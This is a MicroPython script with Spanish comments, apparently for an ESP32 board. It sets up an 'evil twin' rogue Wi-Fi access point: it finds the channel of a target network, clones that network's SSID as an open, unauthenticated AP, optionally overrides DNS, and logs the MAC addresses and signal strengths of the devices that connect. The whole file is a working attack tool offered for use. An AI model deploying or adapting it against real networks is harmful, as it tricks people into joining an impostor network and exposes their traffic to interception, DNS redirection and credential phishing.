import network
from machine import Pin, I2C
import ssd1306
import time


SSID = "" #la ssid a atacar
CHANNEL = 6 # x si devuelve -1
DNS = ""






def get_mac_str(mac_bytes):
    return ":".join(f"{b:02x}" for b in mac_bytes)

def get_victim_channel():
    wlan = network.WLAN(network.WLAN.IF_STA)
    wlan.active(True)
    redes = wlan.scan()
    redes_ordenadas = sorted(redes, key= lambda red: red[3], reverse=True)
    for red in redes_ordenadas:
        raw_ssid = red[0].decode("utf-8", "ignore")
        ssid = raw_ssid if raw_ssid != "" else "<oculta>"

        if ssid == SSID:
            wlan.active(False)
            return red[2] #channel
    wlan.active(False)
    return -1


def config_rogue(ap, channel):
    ap.config(
        ssid=SSID,
        channel=channel,
        authmode=network.AUTH_OPEN,
        hidden=False
    )
    ip, mask, gw, dns = ap.ifconfig()
    if DNS!="":
        dns=DNS
        ap.ifconfig((ip, mask, gw, dns))

def show_ap_configs(ap):
    bssid = get_mac_str(ap.config("mac"))
    ip, mask, gw, dns = ap.ifconfig()
    print("AP configs")
    print(f"ssid: {SSID}")
    print(f"bssid: {bssid}")
    print(f"channel: {ap.config('channel')}")
    print(f"Auth Mode: {ap.config('authmode')}")
    print(f"IP: {ip}")
    print(f"Mask: {mask}")
    print(f"Gateway: {gw}")
    print(f"DNS: {dns}")



def show_users(ap):
    estaciones = ap.status("stations")
    for st in estaciones:
        mac = get_mac_str(st[0])
        if len(st) > 1:
            rssi = st[1]
            print(f"Cliente: {mac} | RSSI: {rssi} dBm")
        else:
            print(f"Cliente: {mac} (RSSI no incluido en este firmware)")

def main():
    
    channel = get_victim_channel()
    if channel == -1:
        channel = CHANNEL


    ap = network.WLAN(network.WLAN.IF_AP)
    ap.active(True)
    config_rogue(ap, channel)
    show_ap_configs(ap)

    try:
        while True:
            show_users(ap)
            time.sleep(1)
    except KeyboardInterrupt:
        ap.active(False)
        print("AP apagado.")

if __name__ == "__main__":
    main()
